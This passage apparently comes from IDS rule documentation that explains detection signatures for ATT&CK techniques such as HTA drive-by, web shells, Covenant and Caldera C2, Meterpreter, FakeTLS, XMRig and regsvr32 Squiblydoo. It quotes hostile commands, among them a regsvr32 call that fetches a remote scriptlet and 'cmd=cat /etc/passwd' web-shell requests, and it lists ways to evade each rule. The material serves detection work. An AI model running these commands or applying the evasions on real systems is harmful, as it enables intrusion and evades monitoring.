**Attack.** A page the victim visits (a "Flash Player Update" lure) serves an `.hta` file; Windows runs it with mshta.exe outside the browser sandbox, so its VBScript (`WScript.Shell`) can run commands. The dataset used Apache and Shadyantra's "HTML Compiler"; the lab trace is a **reimplementation** (Apache serving an inert HTA with the documented markers), and the HTA reading of "HTML Compiler" is the writers' assumption.

**Signal.** HTTP, server to client. MMT 400: a `Content-Type: application/hta` header or the `<hta:application` tag, plus a request path ending in `.hta` as corroboration. Snort 1091475 and Suricata 1092475: the `<hta:application` element in the response body. Suricata 1092476: `Content-Type: application/hta`. Distinctive because only HTAs declare this element or type, and ordinary sites do not serve HTAs.

**Rule logic.** MMT 400: one delay-0 event gated on `http.packet_count`, bounded scan of `tcp.p_payload` (`http.data` is not extracted, a DPI workaround), one alert per matching packet (2: request and response). Snort 1091475: `alert http`, `flow:to_client`, `file_data; content:"<hta:application",nocase`. Suricata 1092475: the same on `file.data`; 1092476: `http.content_type; content:"application/hta"; startswith`. No thresholds. Evidence: reimplementation trace, each rule fired; no strength label.

**Look-alikes.** Pages that mention HTA in prose stayed silent. A legacy intranet that still distributes HTA tools fires; so would an unescaped HTA tutorial page.

**Evasions.** HTTPS, an HTA inside an archive or ISO, an HTA without the optional element (served as text/html it evades every rule), gzip or bodies beyond decompression limits, a tag split across segments (MMT), and mshta with an inline `vbscript:` URL or a scriptlet all evade the rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1189/ — exploit or payload delivered to a browser from a visited site
- Attack: https://learn.microsoft.com/en-us/previous-versions/ms536496(v=vs.85) — HTAs run as trusted applications; the HTA:APPLICATION tag
- Attack: https://raw.githubusercontent.com/beetlestance/Exploit-Kit---Shadyantra/master/README.md — Shadyantra exploit kit README (tool identified by name only)
- Detection: https://attack.mitre.org/techniques/T1218/005/ — DET0506: mshta executing remote HTA content fetched over the network
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2024195, 2024197 and 2024226, HTA downloads by Content-Type

**References.**
- ATT&CK: T1189 https://attack.mitre.org/techniques/T1189/ — Drive-by Compromise; T1218.005 https://attack.mitre.org/techniques/T1218/005/ — System Binary Proxy Execution: Mshta
- CAPEC: none found — searched: fetch_intel T1189 and T1218.005 --capec, CAPEC STIX mapping (no pattern maps)
- CVE: none found — searched: attack.mitre.org T1189 and T1218.005 pages, Microsoft HTA page, ET Open HTA rules, cve.org (HTA abuse is by design)

### Rules 401, 1091480 and 1092480 — T1189 Drive-by Compromise, HTTP2 (Windows executable downloaded over clear-text HTTP)

**Attack.** A drive-by page (`download.html` with a meta refresh) sends the browser to `/payload.exe`, served as `application/x-msdownload`, and the user is lured into running it. The lab trace is a **reimplementation** (Apache serving an inert `MZ` stub), not Shadyantra.

**Signal.** HTTP, server to client: a 200 response (MMT also 206) whose body starts with the DOS/PE magic `MZ`. Suricata 1092480 also requires an executable or octet-stream Content-Type; MMT 401 and Snort 1091480 ignore Content-Type. Distinctive only in context: browsing returns HTML, scripts and media, and a raw PE over clear-text HTTP is the payload step of a drive-by. The writers label the strength differently: MMT 401 a **class signal** (explicitly not presence-only), Snort 1091480 **presence-style**, Suricata 1092480 **policy-style**; all three mean any clear-text executable download matches.

**Rule logic.** MMT 401: one delay-0 event on `tcp.p_payload`; an `em_` function checks the status line, finds the header end within 8 KB and tests the next two bytes (DPI workaround: no status-code attribute). Snort 1091480: `http_stat_code; content:"200"`, `file_data; content:"MZ",depth 2`. Suricata 1092480: `file.data; content:"MZ"; startswith` plus an `http.content_type` pcre (request buffers cannot be mixed in). No thresholds. Evidence: reimplementation trace, one alert each; all three also fire once on the T1566.002 phish-link-download trace, an intended overlap.

**Look-alikes.** pdf, zip and txt downloads and ordinary browsing stayed silent. Legitimate clear-text installer and update downloads fire all three.

**Evasions.** HTTPS, executables inside archives or ISO, encoded or XOR-ed droppers, script payloads, gzip or chunked bodies, headers and body in separate segments (MMT), and (Suricata) an image or text Content-Type all evade the rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1189/ — drive-by delivery to the browser, then download and execution of a payload
- Attack: https://svn.apache.org/repos/asf/httpd/httpd/trunk/docs/conf/mime.types — application/x-msdownload for exe, dll, msi
- Detection: https://attack.mitre.org/techniques/T1189/ — DET0176: suspicious external resource fetches followed by unexpected file drops
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2064060 and 2023768, x-msdownload responses with MZ at the body start

**References.**
- ATT&CK: T1189 https://attack.mitre.org/techniques/T1189/ — Drive-by Compromise
- CAPEC: none found — searched: fetch_intel T1189 --capec, CAPEC STIX mapping (no pattern maps to T1189)
- CVE: none found — searched: attack.mitre.org T1189 page, lab README, cve.org

### Rules 402, 1091485, 1092485, 1092486 and 1092487 — T1505.003 Server Software Component: Web Shell (OS commands in an HTTP parameter)

**Attack.** The attacker plants a server-side script on a web server and drives it over HTTP: commands go in a request parameter (`?cmd=id`, `?cmd=whoami`, POST `cmd=cat /etc/passwd`) and the output comes back in the response. The dataset's tool is Metasploit; the lab trace is a **reimplementation** (an inert CGI on Apache that never executes anything).

**Signal.** HTTP. Requests, client to server: MMT 402 matches a cmd, exec, command, execute or shell parameter, Snort 1091485 only `cmd`, Suricata 1092485 (URI) and 1092486 (urlencoded POST body) cmd, command, exec, execute, shell or run, each with a value starting with a recon command (id, whoami, uname, cat, ls and others). Responses, server to client: MMT 402 and Suricata 1092487 match id(1) output `uid=N(name) gid=N(`. Distinctive because web applications do not take shell commands as parameters and pages do not print id output.

**Rule logic.** MMT 402: one delay-0 event gated on `http.packet_count`, bounded scan of `tcp.p_payload` (DPI workaround), one alert per matching packet (5: three requests, two outputs). Snort 1091485: `http_param:"cmd",nocase` plus an anchored pcre, no fast pattern (accepted), 3 alerts; the writer left out a response rule because the lab CGI echoes one fixed string. Suricata 1092485: `http.uri; content:"="` plus pcre; 1092486: the same on `http.request_body`; 1092487: `http.response_body; content:"uid="` plus pcre; 2, 1 and 2 alerts. No thresholds. Evidence: reimplementation trace; no strength label.

**Look-alikes.** `?cmd=search`, `?cmd=status`, `?cmd=view`, a search for the word whoami and a POST mentioning ls stayed silent. An admin CGI or file manager taking `cmd=ls`, or a page quoting id output, fires.

**Evasions.** Other parameter names, headers or cookies, base64 or encrypted shells (China Chopper, Behinder, Godzilla), JSON or multipart bodies, commands outside the lists, HTTPS, and Meterpreter traffic after deployment all evade the rules; MMT and Suricata match only Unix id output.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1505/003/ — a web script on an accessible server giving the attacker a command interface
- Attack: https://capec.mitre.org/data/definitions/650.html — upload a web shell to a web server
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/master/modules/exploits/multi/script/web_delivery.rb — Metasploit web-delivery module
- Detection: https://www.snort.org/rule_docs/1-498 — id check returned root: uid=0(root) in network traffic
- Detection: https://raw.githubusercontent.com/nsacyber/Mitigating-Web-Shells/master/README.md — network artifacts of web shell access
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2016761 and 2016762 (cmd= in the URI) and 2016245 (uid= output)

**References.**
- ATT&CK: T1505.003 https://attack.mitre.org/techniques/T1505/003/ — Server Software Component: Web Shell
- CAPEC: CAPEC-650 https://capec.mitre.org/data/definitions/650.html — Upload a Web Shell to a Web Server
- CVE: none found — searched: attack.mitre.org T1505.003 page, CAPEC-650 page, ET Open web-shell rules, cve.org (post-access persistence)

### Rules 415, 1091520, 1091521 and 1092520 — T1041 Exfiltration Over C2 Channel (Caldera Sandcat agent over HTTP)

**Attack.** A Caldera Sandcat agent on the victim beacons to the Caldera server with `POST /beacon`, whose body is base64-encoded JSON carrying the host profile and the results of executed abilities, so collected data leaves inside the C2 channel itself. The agent pulls payloads with `POST /file/download` (custom `file`, `platform` and `paw` headers), and the server accepts uploads at `POST /file/upload`.

**Signal.** HTTP, client to server. MMT 415: POST to exactly /beacon, /file/upload or /file/download with Sandcat's default Chrome/60 User-Agent, `Go-http-client/` or `curl/` (curl for uploads is an assumption of the writer). Snort 1091520: POST to exactly /beacon with a body that starts with `eyJ` (base64 of a JSON object) and is all base64; Snort 1091521: POST to exactly /file/download carrying the three custom headers. Suricata 1092520: POST to exactly /beacon whose whole body is one base64 string of 16 or more characters. The paths, headers and encoding are hard-coded in Sandcat's api.go; browsers do not send a bare base64 POST to /beacon or these headers.

**Rule logic.** MMT 415: delay-0 THEN property; event 1 calls `em_caldera_c2(http.method, http.uri, http.user_agent)`, event 2 adds the IP pair; one alert per request. Snort 1091520: `http_method`, `http_uri` "/beacon" with `bufferlen:7`, `http_client_body` "eyJ" depth 3 plus a base64 pcre; 1091521: `http_uri` "/file/download" with `bufferlen:14` and three `http_header` pcres. Suricata 1092520: `http.uri` startswith/endswith /beacon and an anchored base64 pcre on `http.request_body`. No thresholds. Evidence: every attack trace is a lab reimplementation of Sandcat, not the dataset's capture. Snort and Suricata rate both rules strong (tool constants); the MMT writer gives no strength class. Suricata 1092520 was widened after the first lab test to accept a non-JSON base64 body; all engines also fire, correctly, on the G1 lab's Caldera beacon.

**Look-alikes.** Analytics /beacon endpoints receive JSON or form posts from current browsers, which every rule rejects. A Go or curl client posting to an unrelated /file/upload would match MMT 415. No benign trace alerted.

**Evasions.** HTTPS to the C2 hides URI and body from all three engines. A custom User-Agent evades MMT 415; Caldera's other contacts (TCP, UDP, DNS, websocket, GitHub, Slack) and a proxy that rewrites the path evade all. The `/file/upload` exfiltration path is covered by MMT only, because the lab holds no upload.

**Sources.**
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/contact/api.go — API_BEACON "/beacon", base64 beacon body, /file/download headers
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/sandcat.go — default userAgent Chrome/60.0.3112.113
- Attack: https://raw.githubusercontent.com/mitre/caldera/master/app/api/rest_api.py — server routes /file/download and POST /file/upload
- Detection: https://corelight.com/blog/understanding-and-detecting-mitre-caldera-with-zeek — Zeek signatures for Caldera agent C2 and file downloads
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open sid 2043217 "Golang/Sandcat Plugin Activity (POST)"

**References.**
- ATT&CK: T1041 https://attack.mitre.org/techniques/T1041/ — Exfiltration Over C2 Channel
- CAPEC: none found — searched: fetch_intel.py T1041 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page, Sandcat source, ET Open (the technique abuses no vulnerability)

### Rules 416, 1091525, 1091526 and 1092521 — T1104 Multi-Stage Channels (Covenant Grunt default HTTP profile; RDP leg not covered)

**Attack.** After a first stage (an RDP session in the dataset's metadata), the operator runs a Covenant Grunt that polls its HTTP listener as a second C2 stage. With the DefaultHttpProfile it requests /en-us/index.html, docs.html or test.html with a fixed Chrome 41 User-Agent and the Cookie `ASPSESSIONID={GUID}; SESSIONID=1552332971750`, and posts task output as `i=a19ea23062db990386a3a478cb89d52e&data=...&session=75db-99b1-25fe4e9afbe58696-320bea73`.

**Signal.** HTTP, client to server. MMT 416, Snort 1091525 and Suricata 1092521: the Cookie holds the literal `SESSIONID=1552332971750` (Snort and Suricata also require `ASPSESSIONID=`). Snort 1091526: a POST body starting with the profile's fixed `i=` value and holding its fixed `session=` value. These are constants of the shipped profile, sent unchanged by every Grunt; a real server's session id differs per session.

**Rule logic.** MMT 416: delay-0 THEN property, event 1 `#strstr(http.cookie, 'SESSIONID=1552332971750') != 0`, event 2 the IP pair. Snort 1091525: `http_cookie` contents (fast_pattern on the constant); 1091526: `http_method` POST and `http_client_body` content at depth 40 plus the session content. Suricata 1092521: `http.cookie` contents. No thresholds; 3 alerts per engine on the lab trace (1 for 1091526). Evidence: lab reimplementation of the HTTP stage only; Snort and Suricata rate their rules strong (tool constants). All writers note the rules cover the Covenant HTTP element, not the RDP session or the stage-to-stage link.

**Look-alikes.** Classic ASP sites set ASPSESSIONID cookies, but not with this SESSIONID value; a form post with the same i/session pair is implausible. No benign trace alerted.

**Evasions.** An edited or custom Covenant profile, an HTTPS listener, or Covenant's SMB or bridge listeners. The RDP leg of the capture is not detected by any engine.

**Sources.**
- Attack: https://raw.githubusercontent.com/cobbr/Covenant/15b1fad37f29affb75c4652566d0123c20d5afd9/Covenant/Data/Profiles/DefaultHttpProfile.yaml — default URLs, User-Agent, Cookie and POST body constants
- Attack: https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2027792 "Covenant Framework Default HTTP Beacon" (i= &data= &session= body) and 2027793

**References.**
- ATT&CK: T1104 https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels
- CAPEC: none found — searched: fetch_intel.py T1104 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page, the Covenant profile, ET Open (the technique abuses no vulnerability)

### Rules 417, 1091531 and 1091530 — T1665 Hide Infrastructure (Metasploit reverse_http stager behind a proxy)

**Attack.** The operator hides the Metasploit handler behind an HTTP redirector or proxy, so the victim only talks to a front host. The Meterpreter stager checks in with a GET to a random base64url URI whose 8-bit byte sum (checksum8) selects the mode (INITW = 92); the handler replies with the stage as `application/octet-stream` and later polls use a CONN URI (checksum 98). Short URIs are 5 characters, UUID URIs 27 to 128.

**Signal.** HTTP, client to server. MMT 417: a single-segment base64url path, either 4 to 5 characters with GET and checksum8 92, or 27 to 128 characters, not plain hex, with checksum8 in the set 80, 84, 88, 92, 95, 98. The handler routes only these checksums, so ordinary words, file names and hex ids do not match. Snort 1091530: the same URI shape (without the checksum, which Snort cannot compute) followed on the flow by a server reply with Content-Type `application/octet-stream`; only moderately distinctive. The proxy headers (Via, X-Forwarded-For) are not used by either engine.

**Rule logic.** MMT 417: delay-0 THEN property; event 1 calls `em_msf_uri(http.method, http.uri)` (strip query and trailing slash, check charset and length, sum bytes mod 256), event 2 the IP pair. Snort: helper 1091531 (`flowbits:noalert`) matches GET and an `http_uri` pcre and sets `us26.msf.init`; 1091530 (to_client, `flowbits:isset`) needs the octet-stream content type. No thresholds. Evidence: MMT 417 passed on the lab reimplementation plus two crafted traces (long URIs and edge lengths); Snort 1091530 is a weak heuristic, and its 4-character case comes from the lab stager, not the fetched source (minimum 5). No Suricata rule: Suricata 7 cannot compute checksum8 without Lua, which the harness cannot mount, and the lab URI and proxy headers would fit the lab, not the tool (sid 1092522 is reserved).

**Look-alikes.** A random short benign path matches the MMT short form with about 1/256 chance. For Snort, short paths or hash-named blobs served as octet-stream match, and the never-cleared flowbit lets any later octet-stream reply on a keep-alive connection alert. No benign trace alerted.

**Evasions.** HTTPS, a LURI prefix or C2 profile with multi-segment paths, extensions or other content types, stageless payloads, and a proxy that rewrites the URI or content type.

**Sources.**
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/e5ae2aa5121bcc419b131c3ed38cdbe8a6de7764/lib/rex/payloads/meterpreter/uri_checksum.rb — checksum8 constants INITW 92, CONN 98 and URI lengths
- Attack: https://github.com/rapid7/metasploit-framework/blob/master/lib/msf/core/handler/reverse_http.rb — handler stages with Content-Type application/octet-stream
- Attack: https://attack.mitre.org/techniques/T1665/ — Hide Infrastructure
- Detection: none found — searched: web search for Meterpreter URI checksum detection, ET Open emerging-all.rules (checksum8, Meterpreter reverse_http stager URI)

**References.**
- ATT&CK: T1665 https://attack.mitre.org/techniques/T1665/ — Hide Infrastructure
- CAPEC: none found — searched: fetch_intel.py T1665 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page, Metasploit source, ET Open (the technique abuses no vulnerability)

### Rules 418, 1092540 and 1092523 — T1573.002 Encrypted Channel: Asymmetric Cryptography (Metasploit reverse_https, TLS without SNI)

**Attack.** Meterpreter reverse_https wraps its HTTP C2 in a genuine TLS session to the handler. The stager is assumed to connect by IP address, so its ClientHello carries no server_name. The handler presents a certificate generated on the fly by rex-socket (random names, only basicConstraints) or, in the lab, one made with OpenSSL defaults.

**Signal.** TLS, both directions on one connection. MMT 418: a ClientHello with no server_name extension, then within 5 s a cleartext Certificate (TLS 1.2 or older) whose leaf has no subjectAltName; publicly trusted certificates must carry SAN, and browsers send SNI. Suricata 1092523: no SNI on the flow and a certificate subject holding OpenSSL's default `O=Internet Widgits Pty Ltd`; RFC 6066 forbids IP literals in SNI, and public servers use CA-issued certificates. Neither part alone is used by either rule.

**Rule logic.** MMT 418: THEN property, delay 0 to 5 s; event 1 `em_ch_nosni(tcp.p_payload)`, event 2 back-references the reversed 4-tuple and calls `em_cert_nosan(tcp.p_payload)`. It is a DPI workaround (PARTIAL): MMT-DPI 1.10.3 exposes no certificate fields and cannot test an absent attribute. Suricata: helper 1092540 (`tls.sni; bsize:>0`, sets `g3.tls_sni`, noalert); 1092523 needs `flowbits:isnotset` and `tls.cert_subject` content. Evidence: both writers call their rule a heuristic; the attack trace is a reimplementation over real TLS 1.2, and the MMT writer added two real no-SNI traces (with and without SAN) as negative and control. Suricata's link from the OpenSSL subject to the real capture is an assumption. No Snort rule: Snort 3.7.3 has no TLS SNI or certificate buffer, and the lab benign uses the same certificate, so a certificate rule would fail the gate.

**Look-alikes.** Appliances reached by IP with self-made certificates (printers, iLO/iDRAC, NAS, RDP over TLS) are the main false-positive risk. The lab benign TLS uses the same certificate but sends SNI and stayed silent. No benign-noise trace contains a TLS handshake, so their zero is vacuous here.

**Evasions.** TLS 1.3 (encrypted certificate), a CA-issued or filled-in HandlerSSLCert, connecting by hostname, or a certificate split across TCP segments (MMT).

**Sources.**
- Attack: https://raw.githubusercontent.com/rapid7/rex-socket/master/lib/rex/socket/ssl.rb — ssl_generate_certificate: random subject and issuer, only basicConstraints
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/master/lib/msf/core/handler/reverse_https.rb — reverse_https handler
- Attack: https://raw.githubusercontent.com/openssl/openssl/master/apps/openssl.cnf — organizationName_default = Internet Widgits Pty Ltd
- Detection: https://www.rfc-editor.org/rfc/rfc6066.txt — literal IP addresses are not permitted in HostName, so IP-dialled clients send no SNI
- Detection: https://docs.suricata.io/en/suricata-7.0.0/rules/tls-keywords.html — tls.sni and tls.cert_subject sticky buffers

**References.**
- ATT&CK: T1573.002 https://attack.mitre.org/techniques/T1573/002/ — Encrypted Channel: Asymmetric Cryptography
- CAPEC: none found — searched: fetch_intel.py T1573.002 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page and the tool sources (the technique abuses no vulnerability)

### Rules 419, 1091542, 1091541, 1091540 and 1092524 — T1001.003 Protocol or Service Impersonation (FakeTLS)

**Attack.** FakeTLS disguises an RC4-encrypted shell as TLS 1.3. A hand-built ClientHello is answered by a fixed-layout ServerHello, ChangeCipherSpec and four fake records of hardcoded lengths, with no key exchange. Commands then travel as `17 03 03` application_data records whose length equals the plaintext length.

**Signal.** TCP. MMT 419, either direction: a segment made of whole TLS records with an application_data record of 1 to 15 bytes; every real cipher suite adds at least a 16-byte tag or MAC, so such a record cannot occur in real TLS. Snort 1091540: the three-step fixed handshake, ending in the hardcoded 835-byte fake Certificate record (`17 03 03 03 43`). Suricata 1092524 rev 2, client to server: the FakeTLS ClientHello with the cipher list `00 08 13 02 13 03 13 01 00 ff` and an x25519 key_share whose first four bytes repeat client_random[0], session_id[0], client_random[1] and session_id[1]. client.c reseeds `srand(time(0))` before filling the key_share and again before filling the random and session id, so these fields repeat each other; independent CSPRNG output does so with probability about 2^-32. Rev 1 keyed on an all-zero ServerHello random, which came from a bug in the first lab reimplementation (FakeTLS server.go at a8895ce fills the random, session id and key_share with math/rand bytes, lines 59 to 66); see section 8.

**Rule logic.** MMT 419: delay-0 THEN property; event 1 `em_short_appdata(tcp.p_payload, tcp.payload_len)` walks the record headers, requires their lengths to sum to the segment and flags a short type-23 record; event 2 the IP pair. Snort: helper 1091542 (to_server, fixed-offset ClientHello contents) sets `us26.faketls.ch`; helper 1091541 (to_client, isset, fixed ServerHello layout) sets `us26.faketls.sh`; 1091540 (isset) alerts on the 835-byte record header. Suricata 1092524 rev 2: fixed-offset ClientHello contents, `byte_extract` of client_random[0..1] and session_id[0..1], then `byte_test` of the first four key_share bytes against them. The writer rejected the server-side constants: the fixed ServerHello layout is byte-identical to a real OpenSSL TLS 1.3 ServerHello, and Suricata stops raw inspection after the handshake, so the fixed-length fake records are never seen. Evidence: all attack traces are reimplementations. Snort rates its chain medium: on real OpenSSL TLS 1.3 traffic step 2 alone matched, so specificity rests on the cipher list and the 835 length. Suricata 1092524 rev 2 passes on the v3 lab trace (client.c-faithful ClientHello, 2 alerts) and on a crafted client.c trace (4), and is silent on a crafted control with the same layout and independent randoms; its "strong" rev-1 label rested on the lab bug. MMT 419 and Snort 1091540 never used the zero bytes and pass unchanged on all three trace versions.

**Look-alikes.** Real TLS records never go under 16 bytes, so MMT 419 has no known look-alike. For Snort, an OpenSSL 1.1.1-era TLS 1.3 client offering exactly those suites to a server that sends an 835-byte record would match. No benign trace alerted.

**Evasions.** Commands of 16 bytes or more, padding or coalesced records evade MMT 419; changed record lengths, cipher list or session-id length evade Snort; a client that seeds once, or uses a CSPRNG, evades Suricata 1092524; other FakeTLS families are not covered.

**Sources.**
- Attack: https://raw.githubusercontent.com/raykaryshyn/FakeTLS/a8895ce19251b648d2e215c9b960f34e03f7be2a/server.go — record header plus RC4 body, canned handshake record sizes, fixed ServerHello layout
- Attack: https://github.com/raykaryshyn/FakeTLS/blob/a8895ce19251b648d2e215c9b960f34e03f7be2a/client.c — hand-built ClientHello with cipher list 1302/1303/1301/00ff
- Detection: https://www.jstage.jst.go.jp/article/ipsjjip/32/0/32_1114/_pdf — "Can We Create a TLS Lie Detector?", randomness tests on traffic that pretends to be TLS
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2050597 to 2050600 ToneShell FakeTLS, fixed sizes

**References.**
- ATT&CK: T1001.003 https://attack.mitre.org/techniques/T1001/003/ — Data Obfuscation: Protocol or Service Impersonation
- CAPEC: none found — searched: fetch_intel.py T1001.003 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page, FakeTLS repository, ET Open (the technique abuses no vulnerability)

### Rules 420, 1091545, 1091546 and 1092525 — T1496 Resource Hijacking (XMRig miner over Stratum)

**Attack.** The adversary runs the XMRig Monero miner on the victim. XMRig connects to a pool over Stratum (line-delimited JSON-RPC over TCP), sends a `login` with wallet, password and its agent string `XMRig/` plus version, receives jobs, and sends `submit` messages with job_id, nonce and result for each share, spending the victim's CPU.

**Signal.** TCP payload, client to pool, any port. MMT 420: the first `"method"` value is login with `"agent"` and `"pass"` present, or submit with `"job_id"` and `"nonce"`. Snort 1091545 and Suricata 1092525: login with an agent value starting `XMRig/`; Snort 1091546: submit with an 8-hex nonce and a 64-hex result (the CryptoNote share format). These method and key names form the Monero Stratum dialect; generic JSON-RPC (ping, status, get_info) does not combine them.

**Rule logic.** MMT 420: delay-0 THEN property; event 1 `em_stratum(tcp.p_payload, tcp.payload_len)`, a bounded scan; event 2 the IP pair. Snort 1091545: `flow:to_server,established`, contents `"agent"`, `XMRig/` within 16, `"login"` plus whitespace-tolerant pcres; 1091546: three pcres. Suricata 1092525: contents `"agent"` and `XMRig/` and a login pcre. No thresholds. All tolerate whitespace, because real XMRig writes compact JSON and the lab reimplementation spaced JSON; the MMT writer also passed a crafted compact-JSON trace. Snort and Suricata rate their rules strong; Snort cites T1496.001 as well as T1496.

**Look-alikes.** Same-port generic JSON-RPC in the lab stayed silent. Other miners match MMT 420's submit branch and Snort 1091546, and sanctioned mining alerts (policy-violation). A web API posting a similar JSON login near the segment start could match MMT 420.

**Evasions.** Stratum over TLS, mining proxies that re-encode or rename methods, Stratum V2 and the `mining.subscribe` dialect. A custom agent string evades 1091545 and 1092525 but not 1091546 or MMT's submit branch. The HTTPS download of the miner is not covered.

**Sources.**
- Attack: https://raw.githubusercontent.com/xmrig/xmrig/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/net/stratum/Client.cpp — login params login/pass/agent/rigid, submit params id/job_id/nonce/result
- Attack: https://github.com/xmrig/xmrig/blob/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/kernel/Platform_unix.cpp — createUserAgent() builds the XMRig agent string
- Attack: https://attack.mitre.org/techniques/T1496/001/ — Compute Hijacking
- Detection: https://www.snort.org/rule_docs/1-45549 — Talos rule on Stratum data with "method", "agent" and "XMRig"
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2017871 (Stratum subscribe/authorize)

**References.**
- ATT&CK: T1496 https://attack.mitre.org/techniques/T1496/ — Resource Hijacking; T1496.001 https://attack.mitre.org/techniques/T1496/001/ — Resource Hijacking: Compute Hijacking
- CAPEC: none found — searched: fetch_intel.py T1496 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK T1496 and T1496.001 pages, XMRig source, ET Open (the technique abuses no vulnerability)

### Rules 421, 1091550 and 1092526 — T1218.010 System Binary Proxy Execution: Regsvr32 (remote COM scriptlet, cleartext variant)

**Attack.** In "Squiblydoo" the attacker runs `regsvr32 /s /n /u /i:http://host/file.sct scrobj.dll`: the signed Windows binary downloads a COM scriptlet (XML with scriptlet and registration elements) and scrobj.dll runs its script without registering anything, so an application allow-list sees only regsvr32.

**Signal.** HTTP. MMT 421, client to server: a GET whose path before `?` or `#` ends in `.sct`, case-insensitive; script component files are effectively never fetched from the web outside this technique. Snort 1091550 and Suricata 1092526, server to client: a response body holding `<scriptlet` followed by `<registration`, the layout scrobj.dll loads; ordinary web responses do not serve it, and keying on content covers any file name.

**Rule logic.** MMT 421: delay-0 THEN property; event 1 `em_sct_uri(http.method, http.uri)`, event 2 the IP pair; the lab's BITS User-Agent is not used because no source ties it to regsvr32. Snort 1091550: `flow:to_client,established`, `file_data` contents (nocase, distance 0). Suricata 1092526: the same on `file.data`. No thresholds; 2 alerts per engine on the lab trace. Evidence: lab reimplementation of the cleartext HTTP variant. The dataset capture is labelled TLS, where only the SNI is visible, so all three writers expect their rule to miss it; Snort calls its rule weaker for this reason and Suricata a format signature, cleartext only.

**Look-alikes.** Developers or documentation sites serving .sct or .wsc files over HTTP, which is rare. Generic XML does not hold both elements. No benign trace alerted.

**Evasions.** HTTPS (the dataset's own variant), a scriptlet served under another extension or none (evades MMT 421), XML obfuscation between the tags (evades Snort and Suricata), another LOLBin fetching the scriptlet, or a UNC path over SMB.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1218/010/ — Regsvr32 proxy execution, "Squiblydoo"
- Attack: https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.010/T1218.010.md — regsvr32 remote .sct tests
- Attack: https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.010/src/RegSvr32.sct — scriptlet layout
- Detection: https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/ — lists Sigma detections for regsvr32 remote SCT
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2024551 "Likely Malicious Windows SCT Download"

**References.**
- ATT&CK: T1218.010 https://attack.mitre.org/techniques/T1218/010/ — System Binary Proxy Execution: Regsvr32
- CAPEC: none found — searched: fetch_intel.py T1218.010 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page, LOLBAS, ET Open (the technique abuses no vulnerability)

### Rules 1091555 and 1092527 — T1537 Transfer Data to Cloud Account (OneDrive, presence-only)

**Attack.** The adversary moves collected data to a OneDrive account they control by sharing or syncing through the OneDrive web service over HTTPS. Only the TLS handshake is visible on the wire; the transfer to another account happens inside the encrypted session.

**Signal.** TLS ClientHello, client to server, with server_name exactly `onedrive.live.com` (Snort 1091555 and Suricata 1092527). This is not distinctive of an attack: benign OneDrive use carries the same SNI. Both writers label it presence-only; the Snort writer keeps it because the SNI is the only cleartext trace of the technique and personal cloud storage is an established policy alert class. The hostname comes from the capture metadata and lab README.

**Rule logic.** Snort 1091555: `flow:to_server,established`, `ssl_state:client_hello`, `|16 03|` depth 2, `|01|` at offset 5 and `|00 00 11|onedrive.live.com` (the RFC 6066 name type and length prefix, so longer names do not match). Suricata 1092527: `tls.sni` content with bsize 17 (exact match). No thresholds; 3 alerts per engine (3 sessions). Evidence: presence-only, on a lab reimplementation over real TLS; the benign-noise set holds no TLS, so only the lab TLS benign traces are real negatives. No MMT rule: the MMT writer judged an SNI rule presence-only with a near-certain false-positive flood and wrote none.

**Look-alikes.** Every benign consumer OneDrive session alerts; the rules do not tell them apart.

**Evasions.** Other OneDrive or SharePoint hosts (`*.sharepoint.com`, api.onedrive.com), Graph API hostnames, ECH, domain fronting, or another cloud provider.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1537/ — Transfer Data to Cloud Account
- Attack: https://www.rfc-editor.org/rfc/rfc6066.txt — server_name extension layout (name type 0, 2-byte length)
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open POLICY 2014919/2014920 "Possible OneDrive" Client Hello rules
- Detection: https://docs.suricata.io/en/suricata-7.0.0/rules/tls-keywords.html — tls.sni sticky buffer with exact-match idiom

**References.**
- ATT&CK: T1537 https://attack.mitre.org/techniques/T1537/ — Transfer Data to Cloud Account
- CAPEC: none found — searched: fetch_intel.py T1537 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK T1537 page, ET Open

### Rules 1091560 and 1092528 — T1567.002 Exfiltration Over Web Service: Exfiltration to Cloud Storage (Google Drive, presence-only)

